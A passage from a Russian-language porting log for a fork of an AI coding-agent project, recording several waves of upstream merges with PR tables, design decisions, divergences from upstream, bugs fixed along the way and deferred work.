отвечает «ResizeObserver loop limit exceeded» и красной плашкой. Теперь запас
пишется прямо в элемент. Сценарий стал детерминированным: 10 из 10 зелёных с
фиксом и 6 из 6 красных без него.

**Полный диск выглядел как сломанная ветка.** На середине волны `go test ./...` выдал
`[build failed]` в трёх несвязанных пакетах: на `C:` оставалось 76 МБ. Кеш `go-build`
(31 ГБ) и брошенные `Test*`-каталоги в `%TEMP%` (2.9 ГБ) вернули 33 ГБ.

---

## Волна `b1605996 → 257a332b` (теги `1.0.30`–`1.1.1`) — ГОТОВО

**13 не-merge коммитов** (2026-09-10…09-12), **132 файла у upstream**. Новых внешних
зависимостей нет: валидатор JSON-схемы написан руками поверх уже имеющегося
`gopkg.in/yaml.v3`. Портирована шестью PR на стеке веток; каждый перед мерджем
переносился на свежий `main` и проверялся вживую. Между ними вклинился один PR не из
upstream — починка релизного конвейера.

| PR | Ветка | Блок | Выпуск |
| --- | --- | --- | --- |
| #82 | `claude/upstream-wave-test-matrix` | экспресс-`make test`, `TEST_TAG_SETS`, матрица тегов в CI | 0.2.75 |
| #84 | `claude/upstream-wave-lane-resilience` | переигрывание запроса, имя провайдера в ошибках LLM | 0.2.78 |
| #85 | `claude/upstream-wave-agents-on-demand` | вложенные `AGENTS.md` по требованию, консоль/pty, Darwin EPERM | 0.2.79 |
| #86 | `claude/fix-release-binaries-continuations` | не из upstream: сборка пакетов в релизном workflow | 0.2.80 |
| #87 | `claude/upstream-wave-config-check` | `-t / --test-config`, `--dry-run`, встроенная схема | 0.2.81 |
| #88 | `claude/upstream-wave-update-notes` | man/дополнения при обновлении, заметки о выпуске, `DefaultRepo` | 0.2.82 |
| #89 | `claude/upstream-wave-serve-rename` | свод `serve`-переименования, gutter роя, этот файл | — |

### Решения по волне

| Вопрос | Решение |
| --- | --- |
| Объём | Портируем всё |
| Расположение схемы | `internal/config/config.schema.json` встраивается (`go:embed` не выходит за каталог пакета), `docs/config.schema.json` остаётся побайтовой копией для Pages форка. Upstream публикует в отдельный репозиторий сайта, которого у форка нет; здесь дрейф стережёт `TestPublishedSchemaMatchesTheEmbeddedOne`, а чинит `make site-schema` |
| Ключи-переключатели | Были `enabled`, с 0.3.x — `enable`, как в upstream (старое имя читается алиасом). `53e71f7c` взят **без** половины `enabled → enable`; у форка это правильный ключ, поэтому во всех фикстурах опечаткой стало `enbaled`, а подсказкой — `enable` |
| Мгновенный повтор vs `llm_stall_retry` | Повтор встроен первой ступенью форковой лестницы и подчиняется тому же выключателю: `llm_stall_retry: false` означает «вызов без вывода завершает ход», как и до обеих фич |
| `foxxycode http` / `gateway` | Upstream их удалил — их место занял `serve` (upstream issue #188). Форк сохраняет: `http` — команда, которую запускают плагины IntelliJ и VS Code. Прозу переименовали только там, где речь о серверном процессе вообще; `internal/config/http.go` в месте про саму подкоманду `http` не тронут. Флаги, которые upstream вводит для `serve`, получает и `http`, если они нужны тому, кто его запускает (`-t`, `--dry-run`) |
| Скриншоты | Пять PNG upstream (`scheduler-disabled-*`, `issue-195-update-notes-*`) не берём — кадры с брендингом coddy |
| `docs/plans/file-viewer.md` | Взят, но с баннером «upstream design record, not yet ported»: в `docs/plans/` форка лежат записи о том, что **реализовано**, и без пометки файл читался бы как описание существующего экрана |

### Что нашлось по дороге (не из upstream)

Всё найдено тестами или живым прогоном и починено в тех же PR:

- **`swarm.pairing_tokens` не скрывался в `config_get`.** Upstream добавил `pairing_token` и
  `pairing_tokens` в `configSecretPath` **до** рубежа этой волны — форк пропустил, и агент
  читал токен сопряжения роя открытым текстом. `lease_secret` скрывался и раньше — его
  ловит суффикс `_secret`. (#87)
- **`printUsage` не упоминал `serve status|stop|restart` и `serve --daemon`**, хотя бинарь их
  принимает, а дополнения предлагают. Поймал новый `cmd/foxxycode/usage_test.go`, который
  держит три файла упаковки и текст справки в согласии в обе стороны. (#87)
- **У схемы не было границ `1..100` на `compaction.threshold_percent`**, хотя загрузчик их
  проверяет: `-t` сообщал о проблеме ступенью позже, чем мог. (#87)
- **`foxxycode http` не принимал `-t` и `--dry-run`** и отвечал `flag provided but not defined`
  — а это та команда, которую запускают плагины. Флаги перенесены: `--dry-run` применяет
  флаги запуска через тот же `applyStartOverrides`, что `StartHTTP`, и пробует адрес, который
  выбрал бы старт. (#87)
- **Дополнения: общая ветка `http|desktop`** предлагала `--project-trust` (флаг называется
  `--mcp-project-trust`), а `desktop` — флаги, которых он не принимает. Тесты упаковки
  считали вхождения флага по всему файлу и проходили без нужной ветки: флаг есть в списке
  после голого бинаря. Теперь они читают ветку `case` каждой команды. (#87)
- **`foxxycode update` без `--repo` отвечал 404 во всех выпусках.** `DefaultRepo` был
  `hijera/foxxycode-agent` — написание пути Go-модуля; такого репозитория нет, выпуски
  публикуются в `hijera/foxxy-agent`. Исправлено и закреплено регрессионным тестом. (#88)
- **Выпуски 0.2.70–0.2.79 вышли без бинарников.** С `49947500` четыре строки
  `scripts/build-packages.sh` в `release-binaries.yaml` заканчивались литеральными `\r`
  вместо продолжения строки, сборка пакетов падала на `unknown option: r`, и в релиз
  попадали только плагин IntelliJ и VSIX. Починено в #86; 0.2.80 снова несёт 14 файлов.
- **pty-сценарий старта консоли выбирал модель, которой нет в демо-конфиге** — ошибка порта;
  поймал CI, исправлено в том же PR. (#85)
- **`mcp.go` и `skills.go` называли флаги не тем командам.** `--skills-auto-discovery`
  зарегистрирован на `acp`, `cli` и `serve`, но не на `http`; `--mcp-project-trust` — на всех
  четырёх, включая `http`. Комментарии приведены к регистрации флагов. (#89)
- **Инструкция зеркалирования `.cursor/rules`** велела копировать тело `.md` в `.mdc`
  целиком. Это ломает ссылки `@architecture.mdc` (Cursor-диалект указывает на `.mdc`) и
  стирает абзацы, которых нет во второй копии. Инструкция в `workflow.md` исправлена (#89);
  **само расхождение файлов старше этой волны и не сведено** — в `core-modules` у `.md`
  есть «Settings → Subagents» без пары, у `.mdc` — `Pool.Adopt` без пары.

### Расхождения с upstream

- **Первая ступень лестницы, а не отдельная фича.** У upstream нет `llm_stall_retry`, поэтому
  повтор «нет первого байта» стоит сам по себе. Здесь он идёт перед лестницей задержек и
  гаснет вместе с ней. Следствие: один молчащий вызов больше не стоит минуты ожидания и не
  показывает баннер, поэтому сценарий `llm_stall_retry.feature`, называвшийся «retried after
  a pause», переименован под то, что он теперь делает, а второй сценарий тратит свободную
  попытку, чтобы дойти до лестницы.
- **Повтор пустого хода считается в `max_turns`** (как и подсказка, которую он предваряет);
  не считается только повтор «нет первого байта». У upstream так же, но его документация
  этого не разделяет.
- **Darwin EPERM применён шире.** Upstream правит `TerminateProcessGroupByPID`; у форка есть
  ещё `TerminateProcessGroup` — та, через которую идут фоновые задачи — с тем же
  `errors.Is(err, syscall.ESRCH)`. Обе теперь спрашивают `nobodyToSignal`.
- **`sectionFieldRE`.** `validateSubconfigs` форка оборачивает ошибку секции как
  `«<секция>: <поле>: …»`, у upstream — `«<секция>.<поле>: …»`. Без этого находка загрузчика
  вставала на строку секции, а находка схемы про то же значение печаталась рядом вместо того,
  чтобы её накрыть. Чинит адресацию **всех** сообщений этой формы.
- **`foxxycode http` принимает `-t` и `--dry-run`** — у upstream этой команды нет.
  Поверхность `dryrun.SurfaceHTTP` пробует один адрес прослушивания и, как консоль и `acp`,
  не пробует рой: к relay ходит только `serve`.
- **Экспресс-прогон сохраняет `ui-test`** (vitest + `tsc`), которого в `test` у upstream нет;
  `TEST_TAG_SETS` включает форковые `browser`, `http,swarm`, `http,gateway,scheduler,memory`.
  В CI SPA-сьют вынесен в отдельную джобу **рядом** с матрицей, а не перед ней: ошибка типов
  в UI не должна прятать, какая комбинация тегов сломалась.
- **Подсказка планировщика.** Строка `scheduler.disabled` советовала `-scheduler-enabled`.
  Upstream считает этот флаг несуществующим — у форка он есть, на `acp`, `http` и `desktop`.
  Строка всё равно переписана на `foxxycode serve --scheduler`: это рекомендуемый способ
  запустить сервер, а голый `-scheduler-enabled` читался как глобальный флаг. Плагины
  запускают `http`, и в панели IDE работает первая половина подсказки — `scheduler.enable`.
- **i18n:** весь новый пользовательский текст переведён сразу; `messagesParity` и
  `noHardcodedStrings` зелёные.

### Отложено

- Сведение `.claude/rules` и `.cursor/rules` (расхождение старше волны).
- Долг прошлых волн: четыре PNG `docs/assets/screenshot-tool-previews*.png`.
- ~~Остальные ссылки на несуществующий `hijera/foxxycode-agent`: README, `docs/`,
  `docker-compose.yml`, ссылка на GHCR-пакет в `docs/update.md`. Строки про `foxxycode update`
  исправлены в #88.~~ — сделано в #98
- Заведено отдельными задачами: гонка в `TestRequestPermissionDoesNotPersistARelayedPrompt`
  (файл ожидания пишется раньше, чем регистрируется ожидание), флейк `TempDir` в тестах
  браузера на Windows, корневой `AGENTS.md` попадает в промпт дважды — как преамбула правил и
  через `instructions.files` (у upstream так же).

---

## Волна `257a332b → 45aee1ec` (теги `1.1.2`–`1.1.25`) — ГОТОВО

**76 не-merge коммитов в 24 first-parent мерджах** (2026-09-12…09-14), **656 файлов у upstream**
(+50 673 / −3 115). Все коммиты — мейнтейнера upstream, коммитов из форка среди них нет.
Новых внешних зависимостей нет. Портирована тремя PR на стеке веток, разрезанном по темам так,
чтобы каждая зависимость смотрела назад: `set-password` из #230 опирается на #229, таблица
сессий #231 — на канонический `cwd` из #215, хунки #233 и #237 в `filesystem.go` написаны поверх
#231, а `queue_http.go` из #240 использует `writeJSON` из #230.

| PR | Ветка | Upstream | Что |
| --- | --- | --- | --- |
| #91 | `claude/upstream-wave-docs-and-fixes` | #197 #205 #207 #209 #216 `04e5c0fd` · #206 #208 `7a36c34c` #214 #215 #228 #229 | тематическая структура `docs/`, генератор `docsgen` и `make docs-check`; независимые исправления |
| #95 | `claude/upstream-wave-server-features` | #211 #212 #210 · #230 #231 · #232 #234 `424e6620` `82c1f6a1` | инструкции оператора, строгий OpenAI-стрим; вход по паролю, таблица сессий; консоль |
| #100 | `claude/upstream-wave-sessions-and-queue` | #233 · #236 #237 #238 · #239 · #240 | единый вид id и вложенные сессии субагентов, worktree в репозитории, кэш сохранения; строки инструментов; очередь сообщений; этот файл |

#91 смерджен 2026-09-15 как 0.2.93, #95 — 2026-09-15 как 0.2.94; оба перед мерджем переводились на свежий `main`, их заметки в changelog получили номера своих тегов. #100 смерджен последним, 2026-09-17.

#205 (видео в документации) не взят: ролики с брендингом coddy. `7a36c34c` и `424e6620` лежат на
first-parent отдельными коммитами; первый вошёл в #91, второй — в #95.

### Решения по волне

| Вопрос | Решение |
| --- | --- |
| Документация | Тематическая раскладка upstream **и** `internal/docsgen` с `make docs-check` (CI, pre-commit). Ссылки из бинаря, схемы и скила — `github.com/hijera/foxxy-agent/blob/main/docs/…`; слоя сайта coddy.dev и страницы changelog из Releases нет; изображения-доказательства старых PR ушли из `docs/assets` |
| README | Структура обоих README форка сохранена: ссылки перенаправлены, возможности волны добавлены пунктами |
| Вход на `foxxycode http` | `httpserver.login` работает как на `serve`, но прямой локальный клиент (loopback-адрес и `Host`, без `Forwarded`/`X-Forwarded-*`/`X-Real-IP`) считается вошедшим — панели IDE и desktop не меняются; `serve` ведёт себя как у upstream |
| Git worktree | Как у upstream: `<основной checkout>/.foxxycode/worktrees`, плюс исправления форка (папка пропускается снимком хода и `print_tree`, IntelliJ её не индексирует) |
| Нарезка | Три PR на стеке веток, см. таблицу выше |
| Переключатели | Остаются `enabled` (новый `httpserver.login.enable`) |
| `foxxycode http` | Остаётся: его запускают плагины. Флаги и проверки, которые upstream вводит для `serve`, получает и `http`, если они нужны тому, кто его запускает |
| Скриншоты | Кадры с брендингом coddy не берём; на страницах документации — собственные снимки форка (вход, таблица сессий, делегирование в консоли, очередь сообщений) |

### Что нашлось по дороге (не из upstream)

- **Компакция движком форка теряла сжатие на диске (#100).** `State.ReplaceMessagesAndPersist`,
  через который `internal/agent/compaction.go` заменяет старые ходы сводкой, не отмечал историю
  изменённой. С кэшем сохранения из #237 сохранение после компакции решало «ничего не
  изменилось», оставляло на диске длинную историю, а следующий `AddMessage` дописывался к ней —
  после перезагрузки сжатые ходы возвращались. Upstream этого вызова не имеет.
- **Подсветка кнопки очереди не рисовалась и у upstream (#100).** `.composer-run-icon--queue`
  стоит в `styles.css` раньше `.composer-send-play` с той же специфичностью и проигрывала ей.
- **Ответ на позднее уточнение сливался с предыдущим (#100).** Прогон, которым граница хода
  отвечает на сообщение из очереди, не показывал клиентам само сообщение: текст ответа
  продолжал пузырь прежнего ответа до сверки с диском. У upstream так же.
- **Переподключение к ходу рисовало его дважды (#100, только форк).** Форк при повторном
  подключении обрезает переписку до последнего сообщения пользователя и проигрывает ход
  из реле. Ход, прочитавший уточнения, этим последним сообщением больше не начинается.
- **Цикл импортов (#95).** Upstream читает имена переменных входа из `external/httpserver` в
  dry run, а в форке сервер сам импортирует dry run — имена переехали в `internal/webauth`.
- **Логотипы экрана входа — текстовые файлы (#95).** `src/assets/*.svg` — символьные ссылки, а
  чекаут на Windows (`core.symlinks=false`) хранит их текстом; бандл, собранный на Windows,
  встроил бы путь вместо картинки. Экран входа импортирует SVG из `docs/assets`.
- **Генератор документации на CRLF-чекауте (#91).** Регулярные выражения блоков и якорей и
  проверка устаревания ломались на `\r\n`; генератор читает всё как LF, тесты на CRLF-фикстурах.
  Размер симлинка в `docs/assets/INDEX.md` считается по самой ссылке.
- **Таблица «Сессии» не помещается в панель IDE (#95, у upstream так же).** При ширине около 560 px
  столбцы «Создан», «Изменён» и значок удаления строки уходят за край и доступны прокруткой вбок;
  при 1280 px значок обрезан на 17 px. CSS взят у upstream без изменений.
- **Junction на Windows не склеивается с папкой (#91).** Канонический путь «Истории» раскрывает
  короткие имена 8.3 (`C:\Users\3EC2~1` и `C:\Users\<имя>` — один проект) и символьные ссылки, но
  Go 1.25 не раскрывает точки монтирования: сессия под `mklink /J` остаётся отдельным проектом.
- **На этой машине не работает детектор гонок.** ThreadSanitizer падает при старте с
  `failed to allocate … (error code: 87)` на любом пакете, в WSL нет Go. `-race` для пакетов
  волны не прогонялся локально.

### Расхождения с upstream

**#91**
- **UTF-16 в `config.yaml` читается, а не отклоняется.** Upstream отказывается стартовать; форк
  декодирует через `internal/textenc`, `-t` предупреждает, следующее сохранение пишет UTF-8.
- **`GET /foxxycode/sessions?cwd=` — поддерево, а не точное совпадение**: «История» плагинов
  показывает сессии корня проекта и подпапок. `CWDInScope` перестроен на канонической форме.
- **Папки вызовов прежних версий находятся**: имя, которое форк давно писал для id NeuralDeep
  (`functions.foxxycode_todo_plan_replace:0`), остаётся, если проходит новое правило.
- **`7a36c34c` визуально ничего не меняет**: тень в бандле форка уже не рисовалась, правила удалены.

**#95**
- **Прямой локальный клиент `foxxycode http` проходит мимо формы входа** (решение выше), а
  `/foxxycode/ide/*` при включённой защите отвечает только ему.
- **Список сессий не разбирает переписки**: число сообщений считается потоком только для строк
  страницы (`TestListSnapshotsDoesNotReadTranscripts`).
- **`bulk-delete` принимает `cwd`**: панель проекта не удалит чаты других проектов из общего home.
- **#211 поверх #92**: `LoadInstructions` сравнивает файлы на диске (`os.SameFile`).

**#100**
- **#233.** Ошибка генерации id (`session.NewSessionID() (string, error)`) доходит до remote-обработчика,
  запуска субагента и шлюза (`sessionstore.Get/Reset`). Корневые бандлы `sub_*`, записанные
  прежними версиями, остаются в дереве родителя и удаляются вместе с ним — у upstream миграции нет.
  `HandleSessionNew` при повторном открытии ищет вложенную сессию принудительным обходом: второй
  бэкенд на том же home иначе не видит ребёнка, созданного после своего обхода.
  `surfaceBlock()` встаёт после блока контекста хуков в собранном промпте форка.
- **#236.** Подсказка про worktree — секция `sections/agent/git_worktrees.md` собранного промпта,
  а не абзац `agent.md`. Папки веток Subversion остаются в `<home>/worktrees`: у рабочей копии нет
  самоигнорируемого аналога. `.foxxycode/worktrees` (и только эта папка, а не весь `.foxxycode`)
  пропускается снимком хода для отката ветки и `print_tree`; плагин IntelliJ регистрирует
  `directoryIndexExcludePolicy`.
- **#237.** Порядок заголовка форка: закреплённый > `TitleAuto` > выведенный из сообщений.
  `ReplaceMessagesAndPersist` отмечает историю изменённой (см. выше). Кэш хранит полную копию
  переписки, поэтому запись сбрасывается, когда сессия уходит из памяти, откатывается запуск
  субагента или удаляется дерево.
- **#238.** Метка прочтения пишется `PatchSessionMetaActivitySync` до следующего сохранения, поэтому
  открытие чата не поднимает его в «Истории» (`TestSavingAfterMarkingReadKeepsUpdatedAt`).
- **#239.** Строки браузера и SVN сохраняют свои подписи операций, их значок живёт внутри
  неразрывной группы строки; строка SVN сообщает об ошибке своей плашкой, строка браузера
  получает метку и на результат `error:`. У `spawn_agent` цель не повторяет имя агента из
  плашки фоновой задачи. Шапка «Результат» и её стили остались для карточки браузера. Каталог
  названий покрывает `docs_write`, `docs_edit` и `…_job_resume`; русские подписи в терминах форка
  (субагент, каталог, конфигурация, задача планировщика). В таблицу `http-api.md` добавлена
  недостающая строка `/foxxycode/workspace/file`.
- **#240.** Итерации восстановления `llm_stall_retry` (повтор молчащего запроса, лестница
  ожиданий, ожидание лимита, повтор пустого ответа, продолжение оборванного) не читают очередь;
  подсказки петли и пустого ответа читают. Чтение в конце хода считает собственные шаги модели
  (`reactTurn`). Постановка в очередь при ходе в другом процессе на том же home отвечает
  `409 session_busy`. Уточнение хранится с флагом `queued`, который возвращает
  `GET …/messages`; граница хода показывает клиентам сообщение, на которое отвечает. SPA:
  постановка идёт через `handleSend` и следует `ui.send_mode`; переподключение обрезает переписку
  до сообщения без `queued` и читает очередь по REST; строка уточнения встаёт после ожидающих
  строк инструментов и открытого размышления. В BDD агента выключен проход заголовка — он
  забирал шаг у скриптового провайдера.

### Отложено

- Сведение `.claude/rules` и `.cursor/rules` (расхождение старше волны).
- Проверка Stop-хука в цикле форка сравнивает `turn+1` с `max_turns`, не учитывая итерации
  восстановления — до этой волны; очередь сообщений считает шаги правильно.
- Уточнение из очереди — текст: упоминание `@file` не прикладывает файл, как при отправке
  промпта, `@terminal` не раскрывается.
- Кэш сохранения держит копию переписки каждой сессии, пока она в памяти; сброс есть только при
  выгрузке. VS Code показывает `.foxxycode/worktrees` в проводнике (поиск её не индексирует).
- Upstream `docs/assets/video/*` не взяты.
- Не проверено на этой волне: панели IntelliJ (JCEF, Chromium 104) и VS Code вживую — сборки плагина
  ставились в PhpStorm 2022.3.3 только headless, бандл проходит `check:compat`, SPA проверена в
  Chrome; консоль (#232, #234, `/queue`) — на Windows нет pty-стенда; `-race` (см. выше).
- `examples/httpserver/http_e2e_hooks.py` на Windows не проходит: регистратор хука — скрипт
  `#!/bin/sh`, а хуки здесь запускаются через PowerShell (на `main` так же).

---

## Волна `45aee1ec → 04198c85` (теги `1.1.26`–`1.1.41`) — ГОТОВО

**93 не-merge коммита в 16 first-parent мерджах** (2026-09-14…09-19), **420 файлов у upstream**
(+40 925 / −17 581, из них −15 400 — удаление `docs/llms*.txt`). Все коммиты — мейнтейнера
upstream. Тег `1.1.41` — аннотированный объект `cb8a95c6` на коммите `04198c85`; локальных тегов
upstream выше `1.1.32` нет, поэтому порт шёл по SHA. Новых внешних зависимостей нет, одна ушла:
`kuhahalong/ddgsearch` (#279 пишет DuckDuckGo сам). Портирована четырьмя PR на стеке веток, каждая
зависимость смотрит назад: #271 раньше #262 (хунки #262 ссылаются на `sys`/`turnCtx`), #249 раньше
#282/#283 (хук активности хода), #275 до #281 (общие правки `configure-foxxycode`).

| PR | Ветка | Upstream | Что |
| --- | --- | --- | --- |
| #115 | `claude/upstream-1141-core` | #251 · #243 (LLM) · #249 · #271 · #262 | docsgen уважает `.gitignore`; строка вызова по имени; Stop и очередь по ходу сессии; замороженный промпт и кэш; одно окно контекста, `compact_context`, fallback-модели, свёртка в проходах; полный паритет движка `opencode` |
| #116 | `claude/upstream-1141-sessions` | #272 · #277 | теги, архив, закрепления, группировка и меню фильтра; `session_describe`; `docs/llms*.txt` из git |
| #117 | `claude/upstream-1141-tools` | #275 · #276 · #279 · #281 | поставка rpa-скилов и системный источник; движки веб-поиска; `http_request` и сохранение `${VAR}` |
| #118 | `claude/upstream-1141-spa` | #243 (UI) · #274 · #278 · #280 · #282 · #283 | пути относительно сессии, кнопка «вниз», без `content-visibility`, строки вопросов; `since_rev` и три режима подключения; общий `/events`; этот файл |

### Решения по волне

| Вопрос | Решение |
| --- | --- |
| Нарезка | Стек из четырёх PR: ядро → сессии → инструменты → SPA |
| #275 rpa-скилы | Всё как у upstream, включая неудаляемый системный источник `EvilFreelancer/rpa-skills`; `generate-rules` удалён. Поставку отдаёт и форковая `foxxycode http` |
| #262 и движок `opencode` | Полный паритет: общее окно, `compact_context`, REST-компакция как ход, fallback-цепочка, строка прогресса, многопроходная свёртка — на обоих движках |
| #283 общий `/events` | Портирован; при `html[data-embed]` панель сразу берёт поток на вкладку; `check:compat` смотрит и `events-worker.js` |
| `sort=messages` | Лениво через `FileStore.MessageCount`, только когда запрошена эта сортировка; листинг по-прежнему читает только `session.json` |
| Режимы | `session_describe` — plan, docs, ask (agent и debug не ограничены); `compact_context` — plan, как upstream; `http_request` — только agent и debug |
| RU-подписи #243 | Формулировки upstream («размышляю») и его тест |
| Скриншоты | Пересняты своим UI в тех же PR |
| `docs/llms*.txt` | Как upstream: вне git, рендерит сборка сайта |
| `content-visibility` (#278) | Удалён везде вместе с JCEF-обходом форка |
| Консоль `--remote` на занятом ходе | Как upstream: 409 `session_busy` → сверка активности → очередь |

### Расхождения с upstream

- **Теги нового чата.** У upstream их предлагает `POST /describe`, который зовёт веб-клиент; в
  форке заголовок даёт бэкенд-проход заголовков, поэтому `prompts/title.md` просит вторую строку
  `tags: a, b`, а `splitTitleTags` кладёт метки, только если у сессии их ещё нет (#116).
- **Повторное подключение к ходу (#282).** Ревизия снимка едет, как у upstream, пометкой на
  массиве, который возвращает `loadMessages` (форковый `loadMessages` возвращает ровно помеченный
  массив). Форковый trim-гейт теперь работает только в режиме полного реплея; в режимах курсора
  (`Last-Event-ID`) и снимка (`?since_rev=`) он срезал бы шаги, которые больше не придут, — на это
  есть тест, падающий на старом поведении. Этот риск был и до волны: при обрыве реле с курсором.
- **Строка вызова в фоне.** Чип на строке транскрипта остаётся только для делегированного шага
  (`explore · Running`): ребёнок работает в своём транскрипте, и родительская строка — единственное
  место, где видно ожидание. Для фоновой команды, как у upstream, — часы задачи в слоте длительности.
- **Живая строка статуса** стоит весь ход (#282); форковое исключение «parked kinds» ею поглощено.
- **`:has()`** из #243 заменён маркер-классом `permission-preview--shell`, как везде на базе
  Chromium 104.
- **`events-worker.js`** в форке отслеживается в git, как `app.js`: сборка с `-tags ui` без Node
  должна работать из чистого клона. Upstream держит его в `.gitignore`.
- **Словари.** Новые ключи легли в неймспейсы форка (`settings.skills.*`,
  `prompts.permissionMeta.*`, `prompts.permissionQuestion.*`); русская лексика планировщика форка
  («задача планировщика») сохранена.
- **Стоп и реле.** После #283 «Стоп» отпускает поток до ответа; реле, оборванное «Стопом», больше не
  сверяет транскрипт на выходе — иначе в режиме полного реплея снимок снимал бы с экрана ещё не
  сохранённый текст хода.

### Нашлось по дороге

- `Dockerfile` не копировал четыре `foxxycode-logo-mark*.svg`, на которые ссылаются симлинки
  `src/assets`; тест из #243 нашёл это сразу. Теперь копируется глобом, а тест читает симлинки из
  индекса git (на Windows без поддержки симлинков они материализуются обычными файлами).
- Windows-ловушки в тестах upstream: `chmod 0` не запрещает чтение (тест пропускается, как
  `TestFoxxyCodeWorkspaceFileGetUnreadableIs500`), а путь из `filepath.Join`, вклеенный в JSON,
  даёт невалидные escape-последовательности (`filepath.ToSlash`).
- Каталог slash-команд в HTTP- и session-тестах теперь считается от `skills.Bundled()`.
- `http_request`: гейт разрешений вписан в форковый `permissionRequired`, а не в цикл, как у upstream.

### Отложено

- Кадр консоли `--remote` для #249 — нет pty-стенда на Windows.
- ~~Живой прогон на NeuralDeep и проверка панелей IntelliJ (JCEF) и VS Code вживую — после мерджа
  стека.~~ Сделано 2026-09-21 на сборках каждого PR до мерджа (набор `examples/httpserver`,
  точечные live-скрипты, OpenIDE Pro, песочница JCEF, VS Code).

## Волна `04198c85 → e8c15305` (теги `1.1.42`–`1.1.45`) — ГОТОВО

**17 не-merge коммитов в 4 first-parent мерджах** (2026-09-17…09-18), **107 файлов у upstream**
(+6 803 / −386, из них ~5 000 — новый `internal/tgfake`). Тег `1.1.45` — аннотированный объект
`008a09ba` на коммите `e8c15305`. Пять коммитов #285 (`tgfake`, `allowed_updates`, документация
стенда, Windows-переносимость) написаны владельцем форка и ушли в upstream, так что в форк они
возвращаются ребрендом. Новых внешних зависимостей нет. Порт — один PR, по коммиту на upstream PR,
в порядке тегов: хунки #288 в `codex_test.go` стоят на тестах #286.

| Коммит | Upstream | Тег | Что |
| --- | --- | --- | --- |
| `fix: direct chat completions honour their options…` | #286 (`02cdc5b5`) | `1.1.42` | прямая модель в `POST /v1/chat/completions` берёт `max_tokens` / `max_completion_tokens`, `temperature` (и `0`) и `reasoning_effort` запроса на один запрос (`llm.RequestOptions`), без уровня — `reasoning_default`; недопустимое — 400 до сессии и провайдера. Codex-стрим закончен только `response.completed` / `response.incomplete` (`max_tokens`, `content_filter`), `response.failed` несёт код, сбой после дельт не переигрывается |
| `fix(config): warn that max_tokens bounds nothing on a codex model` | #288 (`4be480ef`) | `1.1.43` | `-t`, `--dry-run` и лог старта предупреждают о `max_tokens` на codex-модели |
| `fix(llm): retry a TLS handshake or dial that never completed` | #294 (`7c338eb2`) | `1.1.44` | ретрай `TLS handshake timeout`, dial-таймаута и временной ошибки DNS; раздел в troubleshooting |
| `feat(gateway): an offline Telegram stand (tgfake)…` | #285 (`e8c15305`) | `1.1.45` | `internal/tgfake` + `cmd/tgfake` (фейковый Bot API, `/sim/*`, страница чата, `llmstub`), бот читает `FOXXYCODE_TELEGRAM_API_BASE` и шлёт `allowed_updates`, CI-джоб `gateway` гоняет `examples/gateway/tg_e2e_offline.sh`; этот файл |

### Решения по волне

| Вопрос | Решение |
| --- | --- |
| Нарезка | Один PR, четыре коммита — по одному на upstream PR |
| Живой прогон | NeuralDeep после гейтов; Codex — только на заглушках (входа ChatGPT на стенде нет) |
| Скриншот стенда | Переснят с форковой сборки (`@foxxycode_fake_bot`), а не взят у upstream |

### Расхождения с upstream

- **Провайдеры.** Форковый `withTuning` (stop, deterministic, noThinking) остаётся рядом с новым
  `tempSet`: конструктор `.withTuning(p)`, затем `tempSet`.
- **Codex-стрим.** Форковые чанки прогресса (`response.completed`, reasoning-элемент, `default:`)
  сохранены, но идут через `progress()` с проверкой на `nil`: upstream теперь зовёт `Stream` из
  `Complete` без колбэка, и прямой вызов `onChunk` упал бы. Прогресс по-прежнему мимо `emit`.
- **Прямая модель** в форке не получает `Timeout` из `models[].timeout_ms` — такого ключа в форке нет.
- **Температура при Anthropic thinking** (`9897c9f2`, правка владельца в PR). Upstream отправляет
  запрошенную `temperature` рядом с extended thinking и оставляет отказ бэкенду. Форк отвечает
  400 ещё до сессии, если у `anthropic`-модели включено мышление (уровнем запроса или её
  `reasoning_default`) и температура не `1`: Anthropic с мышлением принимает только `1`.
- **Профили.** `openapi.go` и `docs/reference/http-api.md` перечисляют и `docs`/`debug` там, где
  upstream пишет `agent`/`plan`/`ask`.
- **Windows-коммит #285 (`5177dcd3`)** лёг в основном на код, где форк уже решил то же своим
  способом (`readFile`/`assetSize` в docsgen, симлинки из индекса git в `image_assets_test.go`,
  пропуски POSIX-прав в тестах) — осталась сторона форка, а новые тесты upstream теперь её
  проверяют. Из upstream взяты `GOEXE` в `Makefile` (на Windows сборка пишет
  `build/foxxycode.exe`, форковая копия `DOCS_BINARY` для `make docs` больше не нужна) и сравнение
  `Stale` через `normalize`.
- **`examples/build_foxxycode.sh`** собирает форковый набор тегов плюс `gateway` (без `cli`, как и
  раньше в форке).

### Нашлось по дороге

- `docs/getting-started/configuration.md` в форке называл переменную `CODDY_TELEGRAM_API_BASE` —
  пропущенный ребренд; теперь `FOXXYCODE_TELEGRAM_API_BASE`.
- На Windows-чекауте с CRLF четыре SPA-теста (`backgroundTaskCss`, `composerQueueCss`) падают:
  они ищут правила в тексте `styles.css`; с LF-копией проходят. Волна SPA не трогает; на Linux в
  CI это не видно.

---

## Волна `e8c15305 → 2792691e` (теги `1.1.46`–`1.1.47`) и часть `1.2.9` — ГОТОВО

Два upstream PR: #297 (тег `1.1.46`, `dd6fd09e`) — `/resume` в Telegram, и #298 (тег `1.1.47`,
`3b98e2e3`) — ретрай HTTP/2-сбросов, пинги соединений и stall guard. #298 бьёт в область, где у
форка своё решение (PR #64: продолжение ответа после зависания, лестница 1/3/5, детектор
повторов), а upstream возвращается к ней в 1.2.0 (#329) и 1.2.9 (#351). Поэтому владелец решил
соединить решения, а не заменить одно другим, и сразу взять из #351 (тег `1.2.9`, `61d59d40`)
восстановление после сбоя провайдера (#246) и уведомление об остановке хода (#255). Решения
записаны в «Реестр постоянных расхождений» в начале файла. Порт — один PR; до него смерджены
форковые #123 (трасса соединений), #124 (системный прокси) и #125 (HTTP/2-пинги), на которых
стоит транспорт.

| Коммит | Upstream | Тег | Что |
| --- | --- | --- | --- |
| `feat(gateway): /resume switches a Telegram chat to another session` | #297 (`dd6fd09e`) | `1.1.46` | `/resume` — клавиатура по всем сессиям сервера, запрос по id или заголовку, `sessionstore.Bind`, выбор переживает рестарт шлюза |
| `fix(session): a turn re-reads a session another process changed` | — (форк) | — | ход перечитывает сессию, которую изменил другой процесс (панель IDE и бот после `/resume`); сохранение устаревшей копии не затирает чужой ход |
